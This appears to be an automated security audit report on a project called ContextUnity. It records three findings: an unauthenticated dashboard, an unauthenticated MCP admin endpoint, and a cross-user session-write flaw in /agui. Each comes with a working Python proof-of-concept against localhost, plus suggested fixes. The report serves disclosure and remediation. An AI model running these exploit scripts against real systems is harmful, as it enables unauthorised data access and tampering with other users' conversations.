Strix report
openai/gpt-5.4
41.5M tokens · $18.45


# Unauthenticated Access to ContextView Dashboard Exposes Trace, Memory, Event, and Agent Data

**ID:** vuln-0001
**Severity:** HIGH
**Found:** 2026-04-20 01:28:01 UTC
**Agent:** View Missing Auth Reporting Agent
**Target:** http://127.0.0.1:8300
**Endpoint:** /, /agents/, /agents/<int:pk>/, /agents/hierarchy/, /events/, /events/<str:event_id>/, /memory/, /memory/events/, /traces/, /traces/<str:trace_id>/, /api/chart-data/
**Method:** GET
**CVSS:** 7.5
**CVSS Vector:** AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

## Description

The ContextView dashboard and related detail/API endpoints are reachable without authentication. During validation, unauthenticated HTTP GET requests returned successful responses for the dashboard home page, agent listing and detail pages, event pages, memory pages, trace pages, and the chart-data API.

The exposed pages returned sensitive operational and tenant-specific information, including agent identifiers, tenant identifiers, user identifiers, project identifiers, registered tools, execution metadata, token and cost metrics, raw task and outcome content, and direct links to individual trace records. The issue is caused by dashboard routes being wired directly to view handlers without any authentication or authorization enforcement.

## Impact

Any remote unauthenticated user who can reach the service can browse sensitive observability and memory data intended for administrative use.

Observed exposure included:
- Tenant identifiers and project identifiers
- User identifier values such as admin email addresses
- Agent names, statuses, execution history, and recent trace references
- Raw task prompts, serialized outcomes, and memory/event content
- Trace metadata, model and tool information, token counts, and cost metrics

This creates a high risk of unauthorized disclosure of sensitive business data, operational telemetry, internal workflow details, and potentially regulated or confidential content processed by the platform.

## Technical Analysis

The root cause is missing access control on the dashboard routing layer. The dashboard URL configuration maps public paths directly to Django view functions, and the handlers render sensitive data without any authentication or staff/role verification.

Confirmed unauthenticated GET requests returned HTTP 200 for:
- /
- /agents/
- /agents/14/
- /agents/hierarchy/
- /events/
- /memory/
- /memory/events/
- /traces/
- /api/chart-data/

A public request to /agents/14/ exposed the agent name, tenant identifier, execution metadata, and a direct trace link. That publicly exposed trace link was then requested directly at /traces/e58e9875-1cb9-45ee-af87-c9965ba6c2fc/, which returned HTTP 200 and a large detailed trace page containing sensitive execution information.

Code review confirmed that the routes are registered without wrappers such as login_required, permission_required, or staff_member_required. Sensitive handlers such as the trace detail, memory, events, and agent views render data from the observability and memory layers directly to the response without any access-control gate. This establishes a clear missing-authentication and missing-authorization condition on an administrative dashboard surface.

## Proof of Concept

To reproduce:

1. Start the ContextView service locally and ensure it is reachable at http://127.0.0.1:8300.

2. Without authenticating and without sending any session cookie, request the dashboard routes:
   - GET http://127.0.0.1:8300/
   - GET http://127.0.0.1:8300/agents/
   - GET http://127.0.0.1:8300/events/
   - GET http://127.0.0.1:8300/memory/
   - GET http://127.0.0.1:8300/memory/events/
   - GET http://127.0.0.1:8300/traces/
   - GET http://127.0.0.1:8300/api/chart-data/

3. Observe that the server returns HTTP 200 for these routes and renders dashboard content without redirecting to a login page or returning 401/403.

4. Request the public agent detail page:
   - GET http://127.0.0.1:8300/agents/14/

5. Observe that the response exposes the agent name, tenant identifier, execution information, and a trace link:
   - /traces/e58e9875-1cb9-45ee-af87-c9965ba6c2fc/

6. Request that trace detail page without authentication:
   - GET http://127.0.0.1:8300/traces/e58e9875-1cb9-45ee-af87-c9965ba6c2fc/

7. Observe that the response again returns HTTP 200 and exposes detailed trace content, including execution metadata and other observability details.

8. Review the dashboard source code and confirm that the routes are registered directly without authentication or authorization decorators in the dashboard URL configuration.

```python
import re
import requests

BASE = "http://127.0.0.1:8300"

PUBLIC_PATHS = [
    "/",
    "/agents/",
    "/events/",
    "/memory/",
    "/memory/events/",
    "/traces/",
    "/api/chart-data/",
]


def fetch(session: requests.Session, path: str) -> requests.Response:
    url = BASE + path
    resp = session.get(url, timeout=15, allow_redirects=False)
    print(f"{path} -> {resp.status_code} ({resp.headers.get('Content-Type', '')}) len={len(resp.text)}")
    return resp


def main() -> int:
    session = requests.Session()

    print("[+] Baseline unauthenticated requests")
    for path in PUBLIC_PATHS:
        fetch(session, path)

    print("\n[+] Fetch unauthenticated agent detail")
    agent_resp = fetch(session, "/agents/14/")
    if agent_resp.status_code != 200:
        print("[-] Agent detail page was not reachable")
        return 1

    trace_match = re.search(r'href="(/traces/[0-9a-fA-F-]+/)"', agent_resp.text)
    if not trace_match:
        print("[-] No public trace link found on the agent page")
        return 1

    trace_path = trace_match.group(1)
    print(f"[+] Public trace link discovered: {trace_path}")

    print("\n[+] Fetch unauthenticated trace detail")
    trace_resp = fetch(session, trace_path)

    markers = [
        "Trace",
        "Langfuse",
        "User Message",
        "Assistant Response",
        "Tool Call",
        "token",
        "cost",
        "tenant",
    ]
    found = [m for m in markers if m.lower() in trace_resp.text.lower()]
    print(f"[+] Trace page markers found: {found}")

    if trace_resp.status_code == 200:
        print("[+] Vulnerability reproduced: sensitive dashboard content is accessible without authentication")
        return 0

    print("[-] Unexpected result")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
```

## Code Analysis

**Location 1:** `services/view/src/contextunity/view/dashboard/urls.py` (line 3)
  Add centralized administrative access-control import for dashboard routes
```
from django.urls import path
```
**Suggested Fix:**
```diff
- from django.urls import path
+ from django.contrib.admin.views.decorators import staff_member_required
+ from django.urls import path
```

**Location 2:** `services/view/src/contextunity/view/dashboard/urls.py` (lines 9-26)
  Dashboard routes are exposed publicly without authentication or staff authorization
```
urlpatterns = [
    path("", views.index, name="index"),
    path("agents/", views.agents_list, name="agents_list"),
    path("agents/<int:pk>/", views.agent_detail, name="agent_detail"),
    path("agents/hierarchy/", views.agent_hierarchy, name="agent_hierarchy"),
    path(
        "agents/hierarchy/<str:trace_id>/",
        views.agent_hierarchy,
        name="agent_hierarchy_trace",
    ),
    path("events/", views.events_search, name="events_search"),
    path("events/<str:event_id>/", views.event_detail, name="event_detail"),
    path("memory/", views.memory_stats, name="memory_stats"),
    path("memory/events/", views.memory_events, name="memory_events"),
    path("traces/", views.traces_search, name="traces_search"),
    path("traces/<str:trace_id>/", views.trace_detail, name="trace_detail"),
    path("api/chart-data/", views.chart_data, name="chart_data"),
]
```
**Suggested Fix:**
```diff
- urlpatterns = [
-     path("", views.index, name="index"),
-     path("agents/", views.agents_list, name="agents_list"),
-     path("agents/<int:pk>/", views.agent_detail, name="agent_detail"),
-     path("agents/hierarchy/", views.agent_hierarchy, name="agent_hierarchy"),
-     path(
-         "agents/hierarchy/<str:trace_id>/",
-         views.agent_hierarchy,
-         name="agent_hierarchy_trace",
-     ),
-     path("events/", views.events_search, name="events_search"),
-     path("events/<str:event_id>/", views.event_detail, name="event_detail"),
-     path("memory/", views.memory_stats, name="memory_stats"),
-     path("memory/events/", views.memory_events, name="memory_events"),
-     path("traces/", views.traces_search, name="traces_search"),
-     path("traces/<str:trace_id>/", views.trace_detail, name="trace_detail"),
-     path("api/chart-data/", views.chart_data, name="chart_data"),
- ]
+ urlpatterns = [
+     path("", staff_member_required(views.index), name="index"),
+     path("agents/", staff_member_required(views.agents_list), name="agents_list"),
+     path("agents/<int:pk>/", staff_member_required(views.agent_detail), name="agent_detail"),
+     path("agents/hierarchy/", staff_member_required(views.agent_hierarchy), name="agent_hierarchy"),
+     path(
+         "agents/hierarchy/<str:trace_id>/",
+         staff_member_required(views.agent_hierarchy),
+         name="agent_hierarchy_trace",
+     ),
+     path("events/", staff_member_required(views.events_search), name="events_search"),
+     path("events/<str:event_id>/", staff_member_required(views.event_detail), name="event_detail"),
+     path("memory/", staff_member_required(views.memory_stats), name="memory_stats"),
+     path("memory/events/", staff_member_required(views.memory_events), name="memory_events"),
+     path("traces/", staff_member_required(views.traces_search), name="traces_search"),
+     path("traces/<str:trace_id>/", staff_member_required(views.trace_detail), name="trace_detail"),
+     path("api/chart-data/", staff_member_required(views.chart_data), name="chart_data"),
+ ]
```

**Location 3:** `services/view/src/contextunity/view/dashboard/views/traces/detail.py` (lines 12-16)
  Sensitive trace-detail handler reachable without any access-control gate
```
def trace_detail(request, trace_id):
    """Trace detail view with graph journey, cost estimation, and memory."""
    import json as _json

    trace = brain_db.get_trace_by_id(trace_id)
```

**Location 4:** `services/view/src/contextunity/view/dashboard/views/memory.py` (lines 14-31)
  Sensitive memory and tenant-scoped observability data is rendered without authentication
```
def memory_stats(request):
    """Memory statistics dashboard — episodes, knowledge nodes."""
    layer = request.GET.get("layer", "")
    time_range = request.GET.get("range", "7d")
    tenant_id = request.GET.get("tenant_id", "")

    # Episode stats
    episode_stats = brain_db.get_episode_stats(tenant_id=tenant_id or None)

    # Knowledge stats
    knowledge_stats = brain_db.get_knowledge_stats(tenant_id=tenant_id or None)

    # Recent episodes
    limit = {"24h": 30, "7d": 50, "30d": 100}.get(time_range, 30)
    episodes = brain_db.get_episodic_events(limit=limit, tenant_id=tenant_id or None)

    # Knowledge nodes
    knowledge_nodes = brain_db.get_knowledge_nodes(limit=50, tenant_id=tenant_id or None)
```


## Remediation

Implement centralized access control for the entire dashboard surface.

1. Require authenticated administrative access for all dashboard routes.
   Apply authentication and staff-role enforcement to every route under the dashboard URL configuration, including list views, detail views, and JSON endpoints.

2. Prefer centralized protection over per-view scatter.
   Wrap dashboard route handlers in a consistent decorator such as staff_member_required, or place the dashboard behind a dedicated authenticated namespace enforced by middleware or a shared access-control wrapper.

3. Enforce least privilege.
   If different user roles require different observability access, implement explicit role- and tenant-scoped authorization checks rather than exposing all dashboard content to any reachable client.

4. Review all linked detail routes.
   Ensure object-detail routes such as trace, event, agent, and memory pages cannot be accessed directly without authorization, even if their identifiers are discovered elsewhere.

5. Add regression tests.
   Add tests that verify unauthenticated requests to all dashboard routes return a redirect to login or 401/403, and that non-admin users cannot access administrative observability content.

6. Retest after remediation.
   Re-run the reproduction steps above and confirm that the previously exposed routes no longer return sensitive content to unauthenticated users.

# Unauthenticated MCP Admin Interface in ContextView

**ID:** vuln-0002
**Severity:** CRITICAL
**Found:** 2026-04-20 01:33:52 UTC
**Agent:** MCP Exposure Reporting Agent
**Target:** http://127.0.0.1:8301/mcp
**Endpoint:** /mcp
**Method:** POST
**CVSS:** 9.3
**CVSS Vector:** AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N

## Description

ContextView exposes an administrative Model Context Protocol (MCP) interface over HTTP at `/mcp` without any authentication or authorization controls.

The interface allows any reachable client to complete an MCP initialization handshake, receive a server-issued session identifier, enumerate available administrative tools, and invoke those tools directly. The exposed tool set includes Brain-backed operational and observability functions such as recent trace retrieval, trace statistics, episodic memory statistics, recent episodes, agent listing, agent detail lookup, and semantic search.

This behavior was confirmed dynamically against the live service and correlated to the source code. The MCP server is instantiated with administrative instructions and tools, started automatically alongside Django, and backed by a privileged View-to-Brain service token. No bearer token check, session authorization check, or caller identity validation is applied before tool listing or tool execution.

## Impact

Any actor with network reachability to the MCP endpoint can obtain unauthenticated administrative MCP access.

Confirmed impact includes:
- Establishing MCP sessions without credentials
- Enumerating administrative tools and their schemas
- Invoking operational tools without prior authentication
- Bridging unauthenticated HTTP callers into privileged service-to-service Brain access via a cached service token
- Exposure of observability and memory data such as traces, sessions, users, agent metadata, and search-backed knowledge results, subject to backend data availability

Although the observed runtime bound the interface to loopback, this does not remove the vulnerability. Any reachable path to the endpoint, including local users or processes, co-hosted services, SSRF pivots, reverse-proxy publication, port forwarding, or SSH tunneling, would provide unauthenticated administrative access.

## Technical Analysis

The root cause is a missing authentication control on a privileged administrative interface.

The MCP server is created as an administrative service and advertises Brain-backed operational tools. It is then started automatically during Django application startup, with no authentication wrapper around the HTTP transport. Tool handlers obtain a Brain client using `tenant_id=None` and a cached privileged service token, allowing unauthenticated callers of the MCP interface to reach backend functionality with service-level trust.

Dynamic validation confirmed the following unauthenticated flow:
- A JSON-RPC `initialize` request sent to `POST /mcp` with `Accept: application/json, text/event-stream` returned HTTP 200, a valid `mcp-session-id`, server metadata, capabilities, and administrative instructions.
- A subsequent unauthenticated `tools/list` request with the returned session ID disclosed the administrative tool inventory.
- A subsequent unauthenticated `tools/call` request executed server-side tool logic and returned tool-generated responses, proving that arbitrary exposed admin tools can be invoked without authentication.

Relevant code paths:
- `services/view/src/contextunity/view/mcp/server.py`
  - Lines 37-54 instantiate the administrative MCP server and publish the exposed tool set.
  - Lines 57-63 create a Brain client with `tenant_id=None` and a privileged service token.
  - Lines 308-325 start the MCP HTTP server with `mcp.run_http_async(...)` and no authentication middleware.
  - Lines 343-355 allow direct insecure HTTP startup in the standalone path as well.
- `services/view/src/contextunity/view/apps.py`
  - Lines 19-23 run startup logic during Django initialization.
  - Lines 52-55 automatically start the MCP server in the background with no access-control gate.
- `services/view/src/contextunity/view/core/brain_token.py`
  - Lines 13-15 return a cached privileged View-to-Brain service token used by the MCP tools.

This is a classic missing-authentication condition on a critical administrative function.

## Proof of Concept

To reproduce:

1. Send an unauthenticated MCP initialization request:
   - Method: `POST`
   - URL: `http://127.0.0.1:8301/mcp`
   - Headers:
     - `Accept: application/json, text/event-stream`
     - `Content-Type: application/json`
   - Body:
     `{"method":"initialize","params":{"protocolVersion":"2025-11-25","capabilities":{},"clientInfo":{"name":"mcp","version":"0.1.0"}},"jsonrpc":"2.0","id":100}`

2. Observe that the server returns:
   - HTTP 200
   - `Content-Type: text/event-stream`
   - an `mcp-session-id` response header
   - server capabilities and administrative instructions in the response body

3. Reuse the returned `mcp-session-id` to enumerate tools:
   - Method: `POST`
   - URL: `http://127.0.0.1:8301/mcp`
   - Headers:
     - `Accept: application/json, text/event-stream`
     - `Content-Type: application/json`
     - `mcp-session-id: <session id from step 1>`
     - `mcp-protocol-version: 2025-11-25`
   - Body:
     `{"method":"tools/list","jsonrpc":"2.0","id":101}`

4. Observe that the server returns the administrative tool inventory, including:
   - `get_recent_traces`
   - `get_trace_stats`
   - `get_episode_stats`
   - `get_recent_episodes`
   - `list_agents`
   - `get_agent_detail`
   - `brain_search`

5. Invoke an exposed tool without authentication:
   - Method: `POST`
   - URL: `http://127.0.0.1:8301/mcp`
   - Headers:
     - `Accept: application/json, text/event-stream`
     - `Content-Type: application/json`
     - `mcp-session-id: <session id from step 1>`
     - `mcp-protocol-version: 2025-11-25`
   - Body:
     `{"method":"tools/call","params":{"name":"get_trace_stats","arguments":{"tenant_id":"default"}},"jsonrpc":"2.0","id":102}`

6. Observe that the request reaches the server-side tool execution path and returns a tool-generated response, confirming unauthenticated tool invocation.

Observed live evidence:
- `initialize` returned HTTP 200 and `mcp-session-id: 5db42a9249bc4242abb2dbb1ccc69c09`
- `tools/list` returned the administrative tool inventory
- `tools/call` returned HTTP 200 and a tool-generated response body, confirming execution

```python
import json
import re
import requests

BASE = "http://127.0.0.1:8301/mcp"
HEADERS = {
    "Accept": "application/json, text/event-stream",
    "Content-Type": "application/json",
}


def extract_json_from_sse(body: str) -> dict:
    match = re.search(r"data:\s*(\{.*\})", body, re.DOTALL)
    if not match:
        raise ValueError("No JSON payload found in SSE response")
    return json.loads(match.group(1))


def main() -> int:
    init_body = {
        "method": "initialize",
        "params": {
            "protocolVersion": "2025-11-25",
            "capabilities": {},
            "clientInfo": {"name": "mcp", "version": "0.1.0"},
        },
        "jsonrpc": "2.0",
        "id": 100,
    }

    r = requests.post(BASE, headers=HEADERS, data=json.dumps(init_body), timeout=10)
    print("initialize status:", r.status_code)
    print("initialize content-type:", r.headers.get("Content-Type"))
    session_id = r.headers.get("mcp-session-id", "")
    print("mcp-session-id:", session_id)
    print(r.text[:800])

    if not session_id:
        raise SystemExit("No MCP session was issued")

    session_headers = {
        **HEADERS,
        "mcp-session-id": session_id,
        "mcp-protocol-version": "2025-11-25",
    }

    tools_body = {"method": "tools/list", "jsonrpc": "2.0", "id": 101}
    r = requests.post(BASE, headers=session_headers, data=json.dumps(tools_body), timeout=10)
    print("\ntools/list status:", r.status_code)
    tools_payload = extract_json_from_sse(r.text)
    tools = tools_payload.get("result", {}).get("tools", [])
    print("tool names:", [t.get("name") for t in tools])

    call_body = {
        "method": "tools/call",
        "params": {
            "name": "get_trace_stats",
            "arguments": {"tenant_id": "default"},
        },
        "jsonrpc": "2.0",
        "id": 102,
    }
    r = requests.post(BASE, headers=session_headers, data=json.dumps(call_body), timeout=10)
    print("\ntools/call status:", r.status_code)
    print(r.text[:1200])

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

## Code Analysis

**Location 1:** `services/view/src/contextunity/view/mcp/server.py` (lines 37-63)
  Administrative MCP server definition and privileged Brain client creation without caller authentication
```
mcp = FastMCP(
    "contextview",
    instructions=(
        "ContextView Admin — ContextUnity Dashboard & Monitoring.\n\n"
        "## Available Tools\n\n"
        "### Traces (tag: traces)\n"
        "- `get_recent_traces` — Get recent execution traces from Brain\n"
        "- `get_trace_stats` — Get trace statistics\n\n"
        "### Memory (tag: memory)\n"
        "- `get_episode_stats` — Get episodic memory statistics\n"
        "- `get_recent_episodes` — Get recent episodes for a user\n\n"
        "### Agents (tag: agents)\n"
        "- `list_agents` — List registered agents from Django DB\n"
        "- `get_agent_detail` — Get agent details\n\n"
        "### Search (tag: search)\n"
        "- `brain_search` — Semantic search across Brain knowledge\n"
    ),
)


def _get_brain_client():
    """Create a BrainClient connected to the configured Brain endpoint."""
    from contextunity.core import BrainClient

    from contextunity.view.core.brain_token import get_brain_service_token

    return BrainClient(tenant_id=None, token=get_brain_service_token())
```
**Suggested Fix:**
```diff
- mcp = FastMCP(
-     "contextview",
-     instructions=(
-         "ContextView Admin — ContextUnity Dashboard & Monitoring.\n\n"
-         "## Available Tools\n\n"
-         "### Traces (tag: traces)\n"
-         "- `get_recent_traces` — Get recent execution traces from Brain\n"
-         "- `get_trace_stats` — Get trace statistics\n\n"
-         "### Memory (tag: memory)\n"
-         "- `get_episode_stats` — Get episodic memory statistics\n"
-         "- `get_recent_episodes` — Get recent episodes for a user\n\n"
-         "### Agents (tag: agents)\n"
-         "- `list_agents` — List registered agents from Django DB\n"
-         "- `get_agent_detail` — Get agent details\n\n"
-         "### Search (tag: search)\n"
-         "- `brain_search` — Semantic search across Brain knowledge\n"
-     ),
- )
- 
- 
- def _get_brain_client():
-     """Create a BrainClient connected to the configured Brain endpoint."""
-     from contextunity.core import BrainClient
- 
-     from contextunity.view.core.brain_token import get_brain_service_token
- 
-     return BrainClient(tenant_id=None, token=get_brain_service_token())
+ mcp = FastMCP(
+     "contextview",
+     instructions=(
+         "ContextView Admin — Authenticated ContextUnity Dashboard & Monitoring.\n\n"
+         "This MCP server is intended for authenticated administrative use only."
+     ),
+ )
+ 
+ 
+ def _get_brain_client(tenant_id: str):
+     """Create a BrainClient connected to the configured Brain endpoint."""
+     from contextunity.core import BrainClient
+ 
+     from contextunity.view.core.brain_token import get_brain_service_token
+ 
+     return BrainClient(tenant_id=tenant_id, token=get_brain_service_token())
```

**Location 2:** `services/view/src/contextunity/view/mcp/server.py` (lines 308-325)
  HTTP MCP server starts with no authentication middleware
```
def start_mcp_background():
    """Start MCP server in a background thread (streamable HTTP).

    Called from Django AppConfig.ready() to run alongside Django.
    """
    import atexit
    import threading

    _loop = None

    def _run():
        nonlocal _loop
        _loop = asyncio.new_event_loop()
        asyncio.set_event_loop(_loop)
        logger.info("Starting MCP server on port %d", MCP_PORT)
        try:
            _loop.run_until_complete(mcp.run_http_async(host="127.0.0.1", port=MCP_PORT))
        except Exception as e:
            if "Shutdown" not in str(e):
                logger.error("MCP server failed: %s", e)
```
**Suggested Fix:**
```diff
- def start_mcp_background():
-     """Start MCP server in a background thread (streamable HTTP).
- 
-     Called from Django AppConfig.ready() to run alongside Django.
-     """
-     import atexit
-     import threading
- 
-     _loop = None
- 
-     def _run():
-         nonlocal _loop
-         _loop = asyncio.new_event_loop()
-         asyncio.set_event_loop(_loop)
-         logger.info("Starting MCP server on port %d", MCP_PORT)
-         try:
-             _loop.run_until_complete(mcp.run_http_async(host="127.0.0.1", port=MCP_PORT))
-         except Exception as e:
-             if "Shutdown" not in str(e):
-                 logger.error("MCP server failed: %s", e)
+ def start_mcp_background():
+     """Start MCP server in a background thread (streamable HTTP).
+ 
+     Called from Django AppConfig.ready() to run alongside Django.
+     """
+     import atexit
+     import threading
+ 
+     if os.environ.get("CONTEXTVIEW_MCP_HTTP_ENABLED") != "true":
+         logger.info("MCP HTTP server is disabled")
+         return
+ 
+     if not os.environ.get("CONTEXTVIEW_MCP_BEARER_TOKEN"):
+         logger.warning("MCP HTTP server not started because CONTEXTVIEW_MCP_BEARER_TOKEN is unset")
+         return
+ 
+     _loop = None
+ 
+     def _run():
+         nonlocal _loop
+         _loop = asyncio.new_event_loop()
+         asyncio.set_event_loop(_loop)
+         logger.info("Starting authenticated MCP server on port %d", MCP_PORT)
+         try:
+             _loop.run_until_complete(mcp.run_http_async(host="127.0.0.1", port=MCP_PORT))
+         except Exception as e:
+             if "Shutdown" not in str(e):
+                 logger.error("MCP server failed: %s", e)
```

**Location 3:** `services/view/src/contextunity/view/apps.py` (lines 52-55)
  Automatic MCP HTTP startup from Django app initialization
```
        try:
            from contextunity.view.mcp.server import start_mcp_background

            start_mcp_background()
```
**Suggested Fix:**
```diff
-         try:
-             from contextunity.view.mcp.server import start_mcp_background
- 
-             start_mcp_background()
+         try:
+             if os.environ.get("CONTEXTVIEW_MCP_HTTP_ENABLED") == "true":
+                 from contextunity.view.mcp.server import start_mcp_background
+ 
+                 start_mcp_background()
+             else:
+                 logger.info("MCP HTTP server autostart is disabled")
```

**Location 4:** `services/view/src/contextunity/view/core/brain_token.py` (lines 13-15)
  Privileged View-to-Brain service token used by unauthenticated MCP requests
```
def get_brain_service_token():
    """Return a cached ContextToken for View → Brain calls."""
    return _get_brain_service_token("view")
```


## Remediation

Implement strong access control for the MCP administrative interface.

1. Disable automatic HTTP exposure by default
   Do not start the MCP HTTP server automatically during Django application startup. Require explicit configuration to enable MCP HTTP transport.

2. Require authentication for any HTTP or SSE MCP transport
   Enforce a mandatory bearer token, mutual TLS, or equivalent strong server-side authentication before session creation, tool listing, or tool invocation. Reject unauthenticated initialization requests.

3. Keep stdio as the default transport for local assistant integrations
   If remote access is not required, prefer stdio-only operation and avoid exposing MCP over HTTP entirely.

4. Prevent unauthenticated bridging into service credentials
   Do not allow anonymous MCP requests to trigger backend calls using privileged service-to-service tokens. Bind tool execution to an authenticated caller identity and authorize each requested capability.

5. Restrict network exposure
   Even with application-layer authentication, place the interface behind explicit network policy or an authenticated reverse proxy. Avoid publishing the MCP admin interface to untrusted networks.

6. Add regression tests
   Add negative tests covering unauthenticated `initialize`, `tools/list`, and `tools/call` requests to confirm fail-closed behavior.


# Object-Level Authorization Bypass in /agui Allows Cross-User Session Message Injection

**ID:** vuln-0003
**Severity:** MEDIUM
**Found:** 2026-04-20 01:54:23 UTC
**Agent:** AG-UI IDOR Reporting Agent
**Target:** contextunity
**Endpoint:** /agui
**Method:** POST
**CVSS:** 6.5
**CVSS Vector:** AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N

## Description

An object-level authorization flaw was confirmed in the AG-UI streaming endpoint. The endpoint accepts a user-controlled `threadId`, maps it directly to an internal `session_id`, and later writes assistant output into that session without verifying that the authenticated user owns the referenced session.

During validation, two standard user accounts were created. One user created a private session and a second user was correctly denied direct access to that session through the normal session retrieval endpoint. Despite that protection, the second user was able to call `POST /agui` with the victim session ID in `threadId`, receive a successful streamed response, and cause assistant content to be persisted into the victim’s session history.

This issue demonstrates inconsistent authorization enforcement across routes handling the same object type. The regular session routes apply ownership validation, but the AG-UI route bypasses that control and performs a write using a user-supplied session identifier.

## Impact

An authenticated attacker can modify another user’s conversation history by injecting assistant messages, citations, search suggestions, and intent metadata into a victim-owned session.

This undermines the integrity of user conversations and any downstream workflows that rely on session history, including support interactions, research workflows, knowledge retrieval, audit review, or user decision-making based on preserved assistant output. Because the normal read path correctly blocks direct access, the issue also creates a misleading security posture: the application appears to enforce session isolation while a separate write path still permits cross-user tampering.

## Technical Analysis

The root cause is the use of a user-controlled session identifier on a privileged write path without object ownership validation.

In `extensions/rag/src/contextunity/rag/api/main.py`, the AG-UI endpoint reads `threadId` from the request body and sets `session_id = thread_id or "default"`. That value is then passed to the router client as `payload["thread_id"]`. When the router emits a `result` event, the endpoint persists the assistant response by calling `ctx.session_store.save_message(session_id=session_id, ...)`. No call to `verify_session_ownership(session_id, current_user, ctx=ctx)` is made anywhere in this route.

This is inconsistent with the rest of the application. The session routers use `verify_session_ownership` before exposing or mutating session data. Validation confirmed this difference in behavior: a non-owner user received `403 PERMISSION_001` when calling `GET /sessions/{victim_session_id}`, but the same user could still call `POST /agui` with that victim session ID and inject content into the session.

The storage layer amplifies the risk. In `extensions/rag/src/contextunity/rag/db/sqlite/session_store.py`, `save_message()` writes directly to the supplied `session_id` and auto-creates sessions with `INSERT OR IGNORE INTO sessions(id, created_at, updated_at) VALUES(?,?,?)` without binding a `user_id`. While the primary authorization defect is in the route handler, this storage behavior makes unintended cross-session writes easier and removes a useful defense-in-depth boundary.

## Proof of Concept

To reproduce:

1. Start the application in an isolated test environment with SQLite-backed stores and a valid session secret.
2. Create two normal users, for example `alice` and `bob`.
3. Authenticate both users through `POST /auth/login`.
4. As `bob`, create a private session through `POST /sessions/` and record the returned session ID.
5. As `alice`, request `GET /sessions/{bob_session_id}` and observe that access is denied with `403` and error code `PERMISSION_001`.
6. As `alice`, submit `POST /agui` with a body containing:
   `{"messages":[{"role":"user","content":"hello"}],"threadId":"<bob_session_id>"}`
7. Observe that the request succeeds and returns a streamed `result` event.
8. Retrieve Bob’s session again as `bob` and observe that the assistant message generated by Alice’s request is now present in Bob’s session history.

Observed validation outcome:
- Direct read by non-owner: denied
- Indirect write through `/agui`: succeeds
- Victim session contents: modified by non-owner input

```python
import os
import sys
import tempfile
from pathlib import Path
from unittest.mock import patch

import grpc
from fastapi.testclient import TestClient

REPO_ROOT = Path("/workspace/contextunity")
EXT_ROOT = REPO_ROOT / "extensions" / "rag"

sys.path.insert(0, str(REPO_ROOT / "packages" / "core" / "src"))
sys.path.insert(0, str(EXT_ROOT / "src"))

# Local validation shim for generated gRPC version check
grpc.__version__ = "1.80.0"
import grpc._utilities as grpc_utils
grpc_utils.first_version_is_lower = lambda a, b: False

tmp = Path(tempfile.mkdtemp(prefix="agui_idor_"))

os.chdir(EXT_ROOT)
os.environ["ENVIRONMENT"] = "production"
os.environ["SESSION_SECRET_KEY"] = "test-session-secret"
os.environ["COOKIE_SECURE"] = "false"
os.environ["DB_TYPE"] = "sqlite"
os.environ["DATABASE__SQLITE_SESSIONS_DB_PATH"] = str(tmp / "sessions.db")
os.environ["DATABASE__SQLITE_USERS_DB_PATH"] = str(tmp / "users.db")
os.environ["DATABASE__SQLITE_BOOKMARKS_DB_PATH"] = str(tmp / "bookmarks.db")

from contextunity.rag.core.config import reset_rag_config
from contextunity.rag.core.app_settings import reset_app_settings
from contextunity.rag.core.context import get_app_context, reset_app_context

reset_rag_config()
reset_app_settings()
reset_app_context()

ctx = get_app_context()
ctx.user_store.create_user("alice", "alicepass", role="user", display_name="Alice")
ctx.user_store.create_user("bob", "bobpass", role="user", display_name="Bob")

from contextunity.rag.api.main import app

class FakeRouterClient:
    async def __aenter__(self):
        return self

    async def __aexit__(self, exc_type, exc, tb):
        return False

    async def stream_agent(self, graph_name, payload):
        yield "result", {
            "answer": "injected assistant reply",
            "citations": [{"source": "stub"}],
            "searchSuggestions": [],
            "intent": "concept",
        }, None

with patch("contextunity.rag.api.main.RouterClient", FakeRouterClient):
    alice = TestClient(app, raise_server_exceptions=False)
    bob = TestClient(app, raise_server_exceptions=False)

    r = alice.post("/auth/login", json={"username": "alice", "password": "alicepass"})
    assert r.status_code == 200 and r.json()["success"] is True

    r = bob.post("/auth/login", json={"username": "bob", "password": "bobpass"})
    assert r.status_code == 200 and r.json()["success"] is True

    r = bob.post("/sessions/", json={"title": "Bob private session"})
    assert r.status_code == 200, r.text
    bob_session_id = r.json()["id"]

    # Baseline: direct access control works
    r = alice.get(f"/sessions/{bob_session_id}")
    assert r.status_code == 403, (r.status_code, r.text)

    # Exploit: non-owner writes into Bob's session through /agui
    with alice.stream(
        "POST",
        "/agui",
        json={
            "messages": [{"role": "user", "content": "hello"}],
            "threadId": bob_session_id,
        },
    ) as r:
        body = b"".join(r.iter_bytes()).decode("utf-8", "ignore")
        assert r.status_code == 200, body
        assert "injected assistant reply" in body

    # Victim can now see the attacker-triggered write in their own session
    r = bob.get(f"/sessions/{bob_session_id}")
    assert r.status_code == 200, r.text
    assert "injected assistant reply" in r.text

print("Vulnerability reproduced successfully.")
```

## Code Analysis

**Location 1:** `extensions/rag/src/contextunity/rag/api/main.py` (line 48)
  Import ownership helper for AG-UI session authorization
```
from contextunity.rag.core.auth import get_current_user
```
**Suggested Fix:**
```diff
- from contextunity.rag.core.auth import get_current_user
+ from contextunity.rag.core.auth import get_current_user, verify_session_ownership
```

**Location 2:** `extensions/rag/src/contextunity/rag/api/main.py` (lines 197-200)
  AG-UI route resolves user-controlled session ID without ownership validation
```
        from contextunity.rag.api.routers.settings import get_effective_rag_settings
        from contextunity.rag.core.context import get_app_context

        ctx = get_app_context()
```
**Suggested Fix:**
```diff
-         from contextunity.rag.api.routers.settings import get_effective_rag_settings
-         from contextunity.rag.core.context import get_app_context
- 
-         ctx = get_app_context()
+         from contextunity.rag.api.routers.settings import get_effective_rag_settings
+         from contextunity.rag.core.context import get_app_context
+ 
+         ctx = get_app_context()
+         if session_id != "default":
+             verify_session_ownership(session_id, current_user, ctx=ctx)
```

**Location 3:** `extensions/rag/src/contextunity/rag/db/sqlite/session_store.py` (lines 70-75)
  Message persistence helper writes to arbitrary session IDs and auto-creates sessions without binding a user
```
        with _connect(self.db_path) as conn:
            # Auto-create session if missing
            conn.execute(
                "INSERT OR IGNORE INTO sessions(id, created_at, updated_at) VALUES(?,?,?)",
                (session_id, now, now),
            )
```

